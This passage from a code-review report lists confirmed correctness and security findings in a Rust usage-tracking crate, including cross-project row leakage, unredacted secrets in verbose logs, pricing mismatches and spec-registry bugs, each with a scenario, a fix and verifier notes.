- **Fix:** Add node:test suites with a fake EventSource (constructor recording, manual readyState, dispatch helpers) for subscribe/unsubscribe/reconnect/pagehide, table tests for parsePipelineFromLog with real log samples from the backend, and round-trip tests parseLocation(buildPath(state)) for every Page.
- **Verifier:** No test file exists for sharedEventSource.ts (193 lines, with ref counting, a generation guard and reconnect logic at lines ~95-140), useLive.ts, pipelineState.ts (263 lines), symbolTree.ts, pathDisplay.ts, timeZone.ts, logFormat.ts, sourceHighlight.ts or skillGroups.ts. A grep of every *.test.ts/tsx under src finds no import of these modules. memoryHeadline.test.ts imports only memoryRowAge and memoryRowHeadline, not instantMs (memoryHeadline.ts:30); instantMs shows up only as a fixture field in continuity.test.ts. routes.test.ts has exactly three tests, all about navigateRoute (lines 24, 31, 38), so parseLocation (routes.ts:146), buildPath (:172) and migrateLegacyHash (:230) have no direct tests. This is a coverage gap, not a bug. 'Important' is defensible because the module is stateful.


### ax-usage (37)

#### I111. Project filter for working context and reuse cache is a bare path-suffix match

`crates/ax-usage/src/replication.rs:75` · important · security · effort S · **CONFIRMED**

- **Problem:** Rows of mcp_working_context and mcp_reuse_cache are selected with `substr(scope,-length(?1))=?1` (lines 75, 79, 80). The scope is `session + char(31) + project`, but the separator is not part of the comparison, so any other project whose canonical path ends with this project's path also matches.
- **Scenario:** This project is /workspace (a common container path) or /srv/app, and the same usage.db also holds notes for /home/me/workspace or /backup/srv/app. Exporting history for the first project includes the other project's working-context objectives, facts and reuse-cache rows and sends them to every replica; portable() then cuts the scope at the wrong position.
- **Fix:** Compare with the separator: `substr(scope, -length(?1)-1) = char(31) || ?1` in all three places and in the `sessions` subquery. Add a test with two projects where one path is a suffix of the other.
- **Verifier:** filter() (replication.rs:75, 79, 80) matches with `substr(scope,-length(?1))=?1` and does not include the char(31) separator. project_with (around line 412) shows the scope is built as session||char(31)||project. Any scope whose project path ends with this project's path therefore matches, and portable() (line 111) then cuts the string at the wrong length.

#### I112. Received history overwrites the local global price catalog, and every export carries the whole catalog

`crates/ax-usage/src/replication.rs:415` · important · security · effort M · **CONFIRMED**

- **Problem:** filter() exports model_price_daily, model_benchmark_daily and coding_agent_daily unfiltered (`?1 = ?1`), and project_with inserts every table with INSERT OR REPLACE. These tables are not project-scoped and their primary key is (date, source, model_id), so a peer's rows replace local rows with the same key. verify_with checks schema and row count only. The catalog rows also count toward the 1,000,000-row limit.
- **Scenario:** A replica with a stale or manipulated usage.db sends openrouter rows for today with input_per_mtok = 0. After project(), refresh_price_cache_from_db serves those prices for all projects on this machine: cost reports and budget checks show zero spend. Separately, ~350 models x 365 days adds ~128k rows per year to each project's export until verify fails with `capacity exceeded`.
- **Fix:** Leave the three catalog tables out of TABLES for export/import (each node syncs prices itself), or import them with INSERT OR IGNORE under a distinct source tag. Keep the row cap for project-owned rows only.
- **Verifier:** filter() returns `?1 = ?1` for model_price_daily, model_benchmark_daily and coding_agent_daily (lines 66-72), so the whole catalog is exported. project_with copies every table with INSERT OR REPLACE (line 415) and leaves catalog columns unchanged. verify_with checks only quick_check, the schema and the row count, with a limit of 1,000,000 that the catalog rows count toward (line 268). refresh_price_cache_from_db (pricing.rs:211) reads the latest openrouter rows from that same table, so prices from a peer would be used for cost reports.

#### I113. Tool arguments and response previews are written to the verbose log without redaction

`crates/ax-usage/src/tool_trace.rs:67` · important · security · effort S · **CONFIRMED**

- **Problem:** log_tool_inbound writes up to 3,072 characters of the raw JSON arguments, and log_tool_outbound the first 160 characters of the response, to .ax/mcp-verbose-<date>.log. verbose_enabled is always true (mcp_verbose_log.rs:30) and no redaction is applied, unlike activity.rs::redact_summary.
- **Scenario:** `ax remember` with a body containing an API key, or a prompt passed to ax_preflight that includes `TOKEN=...`, is stored in clear text in the project log file, which is also what the Logging UI serves.
- **Fix:** Run the rendered args and preview through the shared redaction function (key=value secrets and token-shaped strings) before formatting the line; cover it with a test.
- **Verifier:** log_tool_inbound (tool_trace.rs:66-70) writes up to 3,072 characters of the raw serialized args, and log_tool_outbound writes a 160-character preview. append_verbose_log (mcp_verbose_log.rs:91-119) only applies sanitize_one_line (newline and tab replacement) before writing to .ax/mcp-verbose-<date>.log. verbose_enabled always returns true. No redaction is applied. The CLI's ax remember (ax-cli/src/commands/memory.rs:39-47) passes the full memory body as args, so secrets in a memory body end up in the log in clear text.

#### I114. Event ids collide within one millisecond, and the collided event is dropped while reported as stored

`crates/ax-usage/src/activity.rs:222` · important · correctness · effort S · **CONFIRMED**

- **Problem:** uuid_ish() hashes only now_ms() and the process id, so two record_activity calls in the same process and millisecond mint the same event_id. event_id is the PRIMARY KEY and the insert is INSERT OR IGNORE, so the second row is discarded. load_by_idempotency then finds nothing and `.unwrap_or(event)` returns the never-stored event as if it succeeded; the verbose dual-write is skipped too.
- **Scenario:** The MCP server or turn_lifecycle records two activities with different idempotency keys in the same millisecond (concurrent tool calls, or turn start plus a CLI event). The second event never reaches ax_activity_event, yet the caller gets Ok(event).
- **Fix:** Mint ids from a real random source (uuid v4/v7) or add a process-wide AtomicU64 counter to the hash. After the insert, treat rows_affected()==0 with no row for the idempotency key as an error instead of returning the unsaved event.
- **Verifier:** uuid_ish (activity.rs:222-229) hashes only now_ms() and process::id(), so two calls in one process within one millisecond produce the same evt_ id. event_id is TEXT PRIMARY KEY (line 21) and the insert is INSERT OR IGNORE (line 337). If the second call has a different idempotency_key, the row is silently dropped and load_by_idempotency returns None. `.unwrap_or(event)` (line 372) then returns the unstored event as Ok, and inserted=false skips dual_write_verbose. The MCP server spawns these writes concurrently with tokio, so same-millisecond calls can happen.

#### I115. Saving a budget overwrites an unreadable or unparseable config file with a near-empty object

`crates/ax-usage/src/budget.rs:288` · important · correctness · effort S · **CONFIRMED**

- **Problem:** save_global_budget and save_project_context_budget (line 360) read the file with `.ok().and_then(parse).unwrap_or_else(empty object)`. Any read or parse failure is treated as 'no config', the patch is applied to an empty object, and the result is written back with a plain std::fs::write (no temp file plus rename).
- **Scenario:** ~/.ax/config.json or the project's ax.json has a UTF-8 BOM, a trailing comma, or is half-written by another ax process. `ax budget set --monthly 60` (or the context-budget save) replaces the whole file with only budget/context keys; all other settings are gone. A crash during the write leaves a truncated file, which the next save then wipes as well.
- **Fix:** Treat only NotFound as empty; return an error for any other read or parse failure. Write to a temp file in the same directory and rename it over the original.
- **Verifier:** save_global_budget (budget.rs:288-291) and save_project_context_budget (360-363) both use `read_to_string(..).ok().and_then(|s| serde_json::from_str(&s).ok()).unwrap_or_else(empty object)`. Any read or parse error, such as a BOM, a trailing comma or a half-written file, therefore becomes an empty object. The patch is applied to that object and std::fs::write (346, 374) overwrites the file in place without a temp file and rename. Every other key in the file is lost.

#### I116. Inline replies over the base threshold are stored again unscoped, cannot be expanded, and are counted as 'stored'

`crates/ax-usage/src/context_cache.rs:616` · important · correctness · effort M · **CONFIRMED**

- **Problem:** note_session_event stores the body whenever no cache id was passed and tokens >= cache_threshold() (3,000). The MCP server calls it for every tool reply (ax-mcp server.rs:566) with cache_id=None when the reply was passed through inline. That covers graph replies between 3,000 and 12,000 tokens and every exempt tool such as ax_preflight. The copy is written with project=NULL under the unscoped cache_id(body), and the session index row gets that cache_id. ax_expand uses expand_project_cached, which requires project = this project, so the id can never be expanded. session_ledger and context_cache_counts count `cache_id IS NOT NULL` as stored tokens, so tokens that were sent inline are reported as kept out of the prompt.
- **Scenario:** ax_preflight returns 15k tokens inline. A 15k-token copy lands in mcp_context_cache for 7 days with no project owner, ax cache status shows session_stored_tokens += 15000 and session_inline_tokens += 0, and `ax_expand` with that id answers 'No cached MCP reply ... legacy unscoped entry'.
- **Fix:** Do not store a body in note_session_event for replies that went inline (index them with cache_id NULL). If a stored copy is wanted, pass the project root and use project_cache_id so it is scoped and expandable.
- **Verifier:** server.rs passes cache_id=None for CacheOutcome::Passthrough to spawn_note_session_event. note_session_event (context_cache.rs:616-619) then calls store_body whenever tokens >= cache_threshold() (DEFAULT_THRESHOLD 3_000). store_body calls store_project_body with root=None, so project is NULL. Graph tools stay inline up to DEFAULT_GRAPH_INLINE_TOKENS 12_000, and NEVER_STUB tools such as ax_preflight are never stubbed, so these replies take this path. ax_expand (tools.rs:1831) uses expand_project_cached → load_project_body, which requires `project = ?` and returns the 'legacy unscoped entry' error. The session ledger SQL (lines 376, 424) counts `cache_id IS NOT NULL` as stored tokens, so these inline tokens are reported as stored.

#### I117. Imported-session spend is ignored as soon as one usage event exists, so the budget check under-counts

`crates/ax-usage/src/cost_report.rs:193` · important · correctness · effort M · **CONFIRMED**

- **Problem:** apply_session_cost returns early when report.events != 0. collect_report uses it for the month report that feeds project_budget, so one agent that emits agent_usage_event rows suppresses all spend known only from imported sessions for the whole month. Events whose model has no catalog price add 0 to by_day and are only counted as unknown, so they still suppress the session figures.
- **Scenario:** The user works in Cursor (spend known only through imported sessions, say $55 of a $60 budget) and runs Claude Code once, which records a single usage event worth $0.10. `ax budget check` now sums $0.10, reports about 0% and returns allow instead of warn.
- **Fix:** Merge the two sources per agent or session (use sessions for agents with no quoted events, events otherwise) instead of all-or-nothing, and show when a source was excluded.
- **Verifier:** apply_session_cost (cost_report.rs:192-194) returns early whenever report.events != 0. build_report sets events to quoted.len(), which includes unpriced events. Those events only increase unknown and add nothing to by_day. collect_report applies this to month_report, and project_budget(&settings, month, today, &month_report.by_day) then uses only the event-derived by_day. budget_check calls collect_report. So one cheap or unpriced usage event hides all imported-session spend for the month. The doc comment says this precedence is intended ("Quoted usage events win"), but the under-count in mixed-agent use is real.

#### I118. Two writers put incompatible formats in one global marker file, so the turn hook erases the window binding

`crates/ax-usage/src/cursor_state.rs:113` · important · correctness · effort M · **CONFIRMED**

- **Problem:** write_active_cursor_session writes plain text and write_bound_cursor_session (line 173) writes a JSON record to the same ~/.ax/active-cursor-session. bound_session accepts only the JSON form and fails closed on text. ax-cli turn_hook.rs:67 writes the plain form at every turn start, replacing the bound record that session_hook wrote. The file is also one per machine, so a second Cursor window or project overwrites the first one's binding, and the write is not atomic. read_recent_cursor_session/session_if_recent parse only the first line and therefore reject the JSON form.
- **Scenario:** Session hook binds window W to chat C. The user sends a prompt; the turn-start hook rewrites the file as 'C\n'. The next MCP call with window_id=W gets None from read_bound_cursor_session and falls back to the connection or minted session, so cache, notes and logs split across two session ids. With two windows open the bindings alternate.
- **Fix:** Store bindings per window (for example ~/.ax/cursor-sessions/<window>.json) with temp-file plus rename, keep the legacy text marker in a separate file, and have turn_hook update the bound record instead of overwriting it.
- **Verifier:** Both writers target the same ~/.ax/active-cursor-session path. write_bound_cursor_session writes JSON and write_active_cursor_session writes 'id\n'. The installer (ax-installer/src/hooks.rs:558-567) wires Cursor beforeSubmitPrompt as [session-hook, turn-hook start] in that order. session_hook.rs:38 writes the bound JSON, then turn_hook.rs:67 immediately overwrites it with plain text. bound_session (cursor_state.rs:200) runs serde_json::from_str and fails closed on plain text, so server.rs:276 read_bound_cursor_session returns None and resolve_chat falls back to the connection or minted session. The file is one per machine, so two windows overwrite each other's binding. session_if_recent parses only the first line, so it returns the whole JSON line, which is not a valid id. Both writes use plain std::fs::write, which is not atomic.

#### I119. append, compact, handoff and tool notes silently cut bodies at 8,000 bytes

`crates/ax-usage/src/durable.rs:185` · important · correctness · effort S · **CONFIRMED**

- **Problem:** clip() truncates the body to MAX_BODY bytes and the action reports success (`<ax_durable_entry id=.. kind=..>`) with no sign that text was dropped. doc_put, by contrast, rejects an oversized body. The module's purpose is that originals stay searchable, but the tail of any long message is never stored.
- **Scenario:** An assistant appends a 20 KB design note, or a handoff note of 12 KB is written. Only the first 8,000 bytes are saved; a later `search` for a phrase from the end finds nothing and the new chat resumes from a note cut mid-sentence.
- **Fix:** Reject oversized bodies with an explicit error (as doc_put does), or store them in chunks, or at least return and persist a truncated marker with the original length.
- **Verifier:** clip (durable.rs:455-464) silently cuts the body at MAX_BODY = 8,000 bytes. append (185), compact (224), handoff (271) and tool notes (160) all store clip(body) and report success with no truncation flag. doc_put (287-288) rejects oversized bodies instead. No MCP-side size check exists in ax-mcp, so the tail of a long body is lost and cannot be found by search.

#### I120. Compaction accepts any first_kept value and does not hide inherited entries in a fork

`crates/ax-usage/src/durable.rs:218` · important · correctness · effort M · **CONFIRMED**

- **Problem:** `first_kept` is taken from the request and written as the compaction's head without checking that the entry exists, belongs to this conversation, or is below the new compaction id. hide_compacted keeps entries with id >= head, and ids are a global autoincrement shared by all conversations, so a head above the current maximum hides every later entry until ids pass it. working_entries applies hide_compacted to each ancestry slice separately, so a compaction written in a child never hides the parent's entries.
- **Scenario:** 1) An agent sends {action:'compact', summary:'s', first_kept: 999999}. Every entry appended afterwards has id < 999999 and disappears from `read`; the transcript looks empty apart from the summary. 2) A forked chat inherits 400 parent entries and compacts: `read` still returns all 400 parent entries plus the summary, so compaction saves nothing.
- **Fix:** Validate first_kept with entry_visible and require first_kept <= the compaction id (else reject). Compute the working view over the concatenated ancestry so the latest compaction hides everything before its head, including inherited entries.
- **Verifier:** In the compact action (durable.rs:218-235), first_kept comes straight from the request (the tools.json schema only says it is a number) and is stored as head with no check. hide_compacted (591-601) takes the latest compaction and keeps only entries with id >= head plus the compaction itself. Ids are a global autoincrement, so first_kept=999999 hides every entry appended after it until a new compaction is written. working_entries (632-642) calls hide_compacted on each ancestry slice separately, and a child's compaction is not in the parent's slice, so inherited parent entries are never hidden. Scenario 1 needs bad agent input, but the input is not validated.

#### I121. The `outbound preview` line opens a second cluster for every MCP call

`crates/ax-usage/src/mcp_audit.rs:349` · important · correctness · effort S · **CONFIRMED**

- **Problem:** ax-mcp writes `outbound tool=X ...` and then `outbound preview tool=X text=...` (ax-mcp/src/verbose.rs:122-125). In cluster_verbose_lines the first line sets has_outbound; for the second line same_tool requires `!c.has_outbound`, so it is false and a new cluster {tool X, has_inbound=false, has_outbound=true} is pushed.
- **Scenario:** Ten ax_explore calls with non-empty replies produce 20 clusters. verbose_clusters reports 20, tool_mix_from counts explore=20 and graph=20 (only preflight is guarded by has_inbound), which doubles the allowance in the heavy-read-grep check and inflates the capacity used for the untimed correlation percentage. The existing tests never include a preview line.
- **Fix:** Attach non-inbound lines of the same tool to the last cluster even after outbound (start a new cluster only on `inbound`, or on a different tool), and count tool mix only for clusters with has_inbound. Add a test with inbound, outbound, outbound preview.
- **Verifier:** verbose.rs:121-125 writes `outbound tool=X ...` and then `outbound preview tool=X text=...`. parse_verbose_line sets kind to the first word, so the preview line also has kind "outbound". In cluster_verbose_lines (mcp_audit.rs:342-348), same_tool requires !c.has_outbound, which the first outbound line already set, so the preview line pushes a new cluster with has_inbound=false and has_outbound=true. tool_mix_from (686-704) counts explore and graph tools without checking has_inbound (only preflight is guarded), so each such call is counted twice.

#### I122. Domain checks search the text of every log line, including tool arguments and reply previews

`crates/ax-usage/src/mcp_audit.rs:1038` · important · correctness · effort S · **CONFIRMED**

- **Problem:** domain_blob_from (line 389) joins the body of all parsed lines, not only `[ax]` domain lines, although the comment says they are scanned separately. The checks are bare substring tests over that blob: `contains("plugin") && contains("fail")`, `contains("ship-ci") && contains("status=failed")`, `contains("readonly write denied")`, `!contains("lsp enrich")`, and the two halves of a check may come from different lines.
- **Scenario:** A preflight inbound line carries the prompt `why does the plugin loader fail?` in args=. The audit reports `Extractor plugin failures` (medium, -8 points, 200 tokens at risk) although no plugin ran. A prompt mentioning `lsp enrich` likewise hides the LspAvailableUnused finding.
- **Fix:** Build the blob from lines with is_mcp == false only, and match per line on the structured prefix (for example a line starting with `ship-ci` that contains `status=failed`). Add a test with the keywords inside an inbound args payload.
- **Verifier:** domain_blob_from (mcp_audit.rs:389-395) joins the body of every parsed line. The comment at 1021 says domain lines are scanned separately, but the code does not do that. ax-mcp verbose.rs:79 writes `inbound tool={tool} args={rendered}` with the full redacted args, prompt included. The checks at 1023, 1038, 1064 and 1083 are bare substring tests over the blob, so a prompt containing 'plugin' and 'fail' triggers PluginExtractErrors (-8, 200 tokens), and a prompt containing 'lsp enrich' hides LspAvailableUnused.

#### I123. The audit decides `verbose enabled` from env/ship.toml although file logging is always on

`crates/ax-usage/src/mcp_audit.rs:1336` · important · correctness · effort S · **CONFIRMED**

- **Problem:** mcp_verbose_log::verbose_enabled returns true unconditionally (`MCP verbose file logging is always on`), but mcp_audit keeps its own verbose_enabled_for that returns true only for AX_MCP_VERBOSE or a `verbose_mcp` line in ship.toml (matched with starts_with/contains on raw text). The two branches that soften findings for healthy logging depend on it.
- **Scenario:** Default install, no AX_MCP_VERBOSE and no verbose_mcp key; MCP was restarted so the 30 minute window has no clusters but the transcript has timed ax calls. The audit keeps those events (the retain at 1457 is skipped), then emits `Transcript ax calls outside verbose window` (medium, -10) instead of the info finding, and the snapshot shows verboseEnabled=false to the UI.
- **Fix:** Use crate::mcp_verbose_log::verbose_enabled(Some(project_root)) and delete verbose_enabled_for, or remove the flag from ScoreMode and the snapshot if logging can no longer be turned off.
- **Verifier:** mcp_verbose_log::verbose_enabled (line 30) always returns true. mcp_audit::verbose_enabled_for (1336-1355) returns true only for AX_MCP_VERBOSE or a verbose_mcp line in .ax/ship.toml, and audit_project (1427) uses it. With the default config it is false, so the retain at 1457 is skipped and the branch at 1161-1192 emits the medium 'Transcript ax calls outside verbose window' finding (-10) instead of the info one. verbose_enabled is also passed into the snapshot (1496/1520).

#### I124. Model price matching prefers a longer, different catalog id over the exact id

`crates/ax-usage/src/pricing.rs:184` · important · correctness · effort S · **CONFIRMED**

- **Problem:** match_db_entry scores every match by short.len() and keeps the highest score, regardless of how it matched. The branch `short.contains(&lowered)` therefore lets a catalog id that merely contains the requested model beat the exact id, because it is longer. The same logic is copied in pricing_sync.rs lookup_price_as_of (line 613).
- **Scenario:** Model `gpt-4o` with catalog rows `openai/gpt-4o` (short len 6, exact) and `openai/gpt-4o-mini-search-preview` (len 26, superstring): the second wins, so gpt-4o sessions are priced at the mini rate. Same for `claude-sonnet-4` vs `claude-sonnet-4.5`.
- **Fix:** Rank by match kind first: exact full id > exact short id > requested-contains-catalog (longest wins) > catalog-contains-requested (shortest wins). Put the matcher in one function used by both pricing.rs and pricing_sync.rs and add a test with an exact id and a superstring id in the same catalog.
- **Verifier:** pricing.rs:184-196 scores every kind of match as short.len() and keeps the highest score. A superstring catalog id (short.contains(&lowered)) that is longer therefore beats an exact match. For 'gpt-4o', the id 'gpt-4o-mini' (len 11) beats 'gpt-4o' (len 6). An exact match gets no priority. The same logic is copied in pricing_sync.rs:613-626 (lookup_price_as_of).

#### I125. price_as_of(None, date) skips the user override, so daily cost bars disagree with the total

`crates/ax-usage/src/pricing.rs:339` · important · correctness · effort S · **CONFIRMED**

- **Problem:** With a model, price_as_of checks user_override_for first. With None (reference model) it goes straight to the synced catalog and only then to reference_pricing_with_source. The summary total in savings.rs uses reference_pricing(), which honours ~/.ax/pricing.toml.
- **Scenario:** User pins `[models.claude-sonnet] input_per_mtok = 6.0` in pricing.toml and the catalog has claude-sonnet at 3.0. query_savings_summary reports cost_saved_usd_est at 6.0/MTok, while every DailySavings.cost_saved_usd_est is computed at 3.0/MTok; the daily bars sum to half the headline number.
- **Fix:** In the None branch call user_override_for(&ref_model) before lookup_price_as_of, the same order as the Some branch. Add a test that sets an override and compares the daily sum with the total.
- **Verifier:** price_as_of(None) at pricing.rs:340-344 goes straight to lookup_price_as_of(ref_model) and returns any catalog hit, never calling user_override_for. The headline total at savings.rs:1591/1608 uses reference_pricing() -> price_for_model_with_source, which checks user_override_for first (pricing.rs:285). If a user pins the reference model in pricing.toml and the catalog also has it, the daily bars use the catalog rate while the total uses the override.

#### I126. price_history mixes several models into one series

`crates/ax-usage/src/pricing_sync.rs:520` · important · correctness · effort S · **CONFIRMED**

- **Problem:** The query filters with `model_id LIKE '%model%' OR display_name LIKE '%model%'`, orders by date DESC and applies `LIMIT days`. Rows of every matching model are returned together, the limit counts rows not days, and `%`/`_` in the input act as wildcards.
- **Scenario:** price_history("claude-sonnet", None, 30) with six Claude Sonnet variants in the catalog returns the last five days of all six models interleaved (30 rows), so the chart jumps between 3.0 and other rates and covers 5 days instead of 30. The module's own test queries with "claude-sonnet".
- **Fix:** Resolve the input to one model_id first (reuse the shared matcher from the first finding), then query `WHERE source = ? AND model_id = ? AND date >= date('now', ?)`.
- **Verifier:** price_history (pricing_sync.rs:514-527) uses `%model%` LIKE on model_id or display_name, filters only by source, orders by date DESC and applies `LIMIT days`. Rows from every matching model are mixed together, the limit counts rows instead of days, and the input's `%` and `_` are not escaped.

#### I127. Per-session savings count every MCP call in the time window, from any project or other session

`crates/ax-usage/src/savings.rs:1520` · important · correctness · effort M · **CONFIRMED**

- **Problem:** SESSIONS_SQL fills mcp_calls_in_window and tokens_saved_in_window with correlated subqueries that filter only on `m.created_at BETWEEN s.started_at AND s.ended_at`. There is no project or session condition, so overlapping sessions each claim the same calls.
- **Scenario:** Two agents work at the same time (a Cursor chat in project A and Claude Code in project B, or a parent session and a long idle one). Each row reports the union of both sessions' savings; aggregate_sessions_by_model then sums them, so by_model tokens_saved_est and cost_saved_usd_est exceed the period total.
- **Fix:** Record the session id on mcp_call_log (the verbose log already has session/turn correlation) and join on it; until then restrict by project and divide or flag overlapping windows. Add a test with two overlapping sessions.
- **Verifier:** SESSIONS_SQL (savings.rs:1517-1530) fills both subqueries with only `m.created_at BETWEEN s.started_at AND s.ended_at` (plus savings_eligible). There is no project or session condition. aggregate_sessions_by_model (around 1147-1170) sums s.tokens_saved_in_window and input_cost_usd(...) per model, so sessions that overlap in time each count the same mcp_call_log rows.

#### I128. Session token totals add usage once per JSONL line, with no dedupe per API response

`crates/ax-usage/src/savings.rs:1946` · important · correctness · effort M · **CONFIRMED**

- **Problem:** add_usage_from_message adds usage for every assistant line. Claude Code writes one line per content block of the same API response (same message id), each carrying the same usage object, so one response is counted several times. In addition process_claude_line (1978-1984) uses `v.get("message").unwrap_or(&v)` and then calls add_usage_from_message for both msg and v; for a flat line (no `message` wrapper, role=assistant, usage present) both calls hit the same object and the usage is added twice.
- **Scenario:** An assistant turn with a thinking block, a text block and two tool_use blocks is stored as four lines with identical usage {input_tokens: 2000}; the session shows 8000 input tokens and four agent_usage_event rows, so session_cost_usd_est and the cost report are about 4x too high for that turn.
- **Fix:** Track seen (message.id, requestId) per file and count usage once per id; skip the second add_usage_from_message call when `message` is absent. Add a fixture with a multi-block response.
- **Verifier:** add_usage_from_message (savings.rs:1924-1963) adds usage for every line with no dedupe by message id or request id. Claude Code writes one JSONL line per content block, each carrying the same message.id and usage, so one response is counted once per block. For a flat line (no 'message' key, role=assistant, usage present), msg == &v (1978). Lines 1982 and 1984 then both call add_usage_from_message on the same object. The capture flag only stops a second event row; the token totals are still added twice.

#### I129. Cursor usage events are stored with the session uuid as their project

`crates/ax-usage/src/savings.rs:2098` · important · correctness · effort S · **CONFIRMED**

- **Problem:** import_cursor_file derives `project` from path.parent().file_name(). Cursor transcripts live at agent-transcripts/{id}/{id}.jsonl, so the parent directory name is the session id, not the project. (The Claude importer stores the ~/.claude/projects slug, also not a path.)
- **Scenario:** Any imported Cursor session: agent_usage_event.project = "218bb987-...". Cost-by-project groups each chat as its own project, and replication.rs `agent_usage_event ... project=?1` (canonical project path) never matches, so these rows and their agent_session_log rows are never exported.
- **Fix:** For Cursor take the directory two levels above agent-transcripts (the project slug) and map slugs back to project paths (cursor_project_slug of known roots), or store the slug in a separate column and keep `project` for real paths only.
- **Verifier:** import_cursor_file (savings.rs:2069-2104) takes session_id from path.parent().file_name(), and at 2098-2102 takes project from the same path.parent().file_name(). For agent-transcripts/{id}/{id}.jsonl (doc comment at 2167) both give the chat uuid. replication.rs:77 filters agent_usage_event on project=?1, and :85 filters agent_session_log through that table. ?1 is context_cache::project_scope(root) (replication.rs:134), so Cursor rows never match and are never exported. The Claude importer (around 2058-2063) also stores the parent directory name, which is the projects slug.

#### I130. Plan selections and plan edits made after a spec re-approval are never flagged for compatibility review

`crates/ax-usage/src/spec_hierarchy.rs:976` · important · correctness · effort M · **CONFIRMED**

- **Problem:** write_approval marks only the selections that exist at approval time. select_plan always inserts with the default compatibility 'current' and does not compare the plan revision's spec_content_hash with the approved spec. revise_plan (line 560) copies spec_version and spec_content_hash from the previous plan revision, so later plan revisions keep pointing at the superseded spec.
- **Scenario:** Spec v1 approved, plan v1 written against it. Spec v2 with a different body is approved while no selection exists. A workstream then selects plan v1 (or a new plan v2 edited afterwards): the selection is 'current' although the plan was written against the superseded spec, and no review is requested.
- **Fix:** In select_plan compute compatibility from the approved spec hash versus the plan revision's spec_content_hash; in revise_plan decide explicitly whether the new revision is rebased onto the current spec revision.
- **Verifier:** select_plan (spec_hierarchy.rs:944-990) inserts into plan_selections without a compatibility value, so the column default 'current' (line 113) applies, and it never compares the plan revision's spec_content_hash with the currently approved spec. write_approval (381-425) flags only selections that already exist at approval time (UPDATE plan_selections ... WHERE r.spec_content_hash != body_hash). revise_plan (523-568) copies spec_id/spec_version/spec_content_hash from the previous revision. No other code reads spec_content_hash or sets compatibility_review_required, so a plan selected after a spec re-approval is never flagged.

#### I131. revise_spec treats a missing spec as version 0 and can create an orphan revision

`crates/ax-usage/src/spec_hierarchy.rs:1284` · important · correctness · effort S · **CONFIRMED**

- **Problem:** `SELECT MAX(version)` always returns one row; for an unknown spec the value is NULL. It is decoded as i64 through fetch_optional, and sqlx-sqlite 0.8.6 decodes NULL to 0 (types/int.rs: `Ok(value.int64())`). `latest` is therefore Some(0) and the "missing spec" branch is unreachable.
- **Scenario:** POST revise with {"specId":"ghost","basedOn":0,...} inserts spec_revisions (ghost, 1, draft) with no row in specs. With any other basedOn the caller gets "conflict" plus a conflict payload instead of "missing spec". The same decode is used for head_version in spec_conflict_json and conflict_json.
- **Fix:** Query `SELECT version ... ORDER BY version DESC LIMIT 1` as in revise_plan, or decode as Option<Option<i64>> and flatten; also check that the specs row exists. Add a test for an unknown spec id.
- **Verifier:** revise_spec (spec_hierarchy.rs:1284-1292) decodes `SELECT MAX(version)` as Option<i64> through fetch_optional. An aggregate always returns one row, and for an unknown spec its value is NULL. sqlx-core 0.8.6 row.rs:118 skips the type check when the value is NULL, and sqlx-sqlite 0.8.6 types/int.rs:115-116 decodes i64 as Ok(value.int64()), which gives 0 for NULL. So latest is Some(0) and the 'missing spec' branch cannot be reached. With basedOn=0 it inserts version 1 into spec_revisions. That table has no foreign key to specs (schema lines 19-31), so the row is an orphan. Any other basedOn returns 'conflict', and spec_conflict_json's head_version is likewise Some(0).

#### I132. Turn finish re-imports the approved SPEC.md as a second spec, rebinds the session to it, and adds a duplicate draft every turn

`crates/ax-usage/src/spec_registry.rs:165` · important · correctness · effort M · **CONFIRMED**

- **Problem:** on_turn_finished captures every changed docs/specs/*.md or docs/plans/*.md file with spec id slug(file). For the mirror file that approve_revision itself writes (docs/specs/<id>/SPEC.md) this yields a different id ("docs-specs-<id>-spec-md"). capture_finished_plan then creates that spec, inserts a draft, and bind_session upserts the session onto it. Dedupe is only per (spec, session, turn) via revision_for_turn, with no content-hash check, so each later turn inserts another identical draft.
- **Scenario:** Approve spec "registry" -> docs/specs/registry/SPEC.md is written and is uncommitted. Next `ax turn finish` sees it in git status, creates spec "docs-specs-registry-spec-md" v1 draft and rebinds the session. spec_context_block now reports "approved: none" for the wrong spec, no delivery is recorded, and every further turn while the file is dirty appends v2, v3, ... with the same body.
- **Fix:** Skip files that equal the markdown_path of an existing spec (sync_markdown already handles them), derive the id from the spec directory name rather than the whole path, skip the insert when latest_with_body matches, and do not rebind a session that already has a binding.
- **Verifier:** on_turn_finished (spec_registry.rs:165-183) passes every changed docs/specs/*.md file to capture_finished_plan with spec_id = slug(file). For docs/specs/registry/SPEC.md that id is 'docs-specs-registry-spec-md'. Source is 'file', so the is_plan_request gate (line 109) does not apply. Dedupe goes only through revision_for_turn (spec, session, turn), and there is no content-hash check, so each turn inserts another draft and bind_session upserts the binding onto the new id. git_changed_since includes `git status --porcelain` entries, so an uncommitted SPEC.md is picked up on every turn. The bound spec has no approved revision, so no delivery is recorded and spec_context_block shows 'approved: none'. This holds on the default path: hierarchy_enabled is false unless the hierarchy_v2 flag is set to '1'.

#### I133. sync_markdown reports a permanent false conflict when the approved body ends with a newline

`crates/ax-usage/src/spec_registry.rs:335` · important · correctness · effort S · **CONFIRMED**

- **Problem:** content_hash is hash_text(body) of the body exactly as stored. approve_revision writes `body + "\n"`. sync_markdown hashes the file with all trailing newlines stripped. Bodies captured from files (on_turn_finished passes the raw read_to_string result) normally end in "\n", so the two hashes can never match.
- **Scenario:** A docs/plans/x.md file is captured (source "file") and approved. Every following preflight shows `delivery: conflict` with differing approvedHash/fileHash, and the first one inserts a spurious draft revision of the same text without the newline.
- **Fix:** Normalise once: trim trailing newlines before storing and hashing in insert_revision (or compare `file == body + "\n"` exactly). Add a test with a body that ends in a newline.
- **Verifier:** hash_text (spec_registry.rs:1354) hashes the bytes unchanged. on_turn_finished (167-178) passes the raw read_to_string body for docs/specs or docs/plans files to capture_finished_plan, which does not trim on the legacy path (hierarchy_v2 defaults to '0', spec_hierarchy.rs:72). insert_revision stores hash_text(body) with the trailing newline. approve_revision writes body+"\n" (235). sync_markdown compares hash_text(text.trim_end_matches('\n')) with approved.content_hash (335-336), and these never match. The first call inserts a trimmed draft (339-353). Later calls skip the insert because latest_with_body finds that draft, but they still return Some(conflict), so every preflight shows delivery: conflict. Plan-dir imports pass body.trim() and are not affected; only the turn-file path is.

#### I134. Every preflight rebinds live sessions to the newest ~/.cursor/plans file and to any plan that mentions an axs_ id

`crates/ax-usage/src/spec_registry.rs:1034` · important · correctness · effort M · **CONFIRMED**

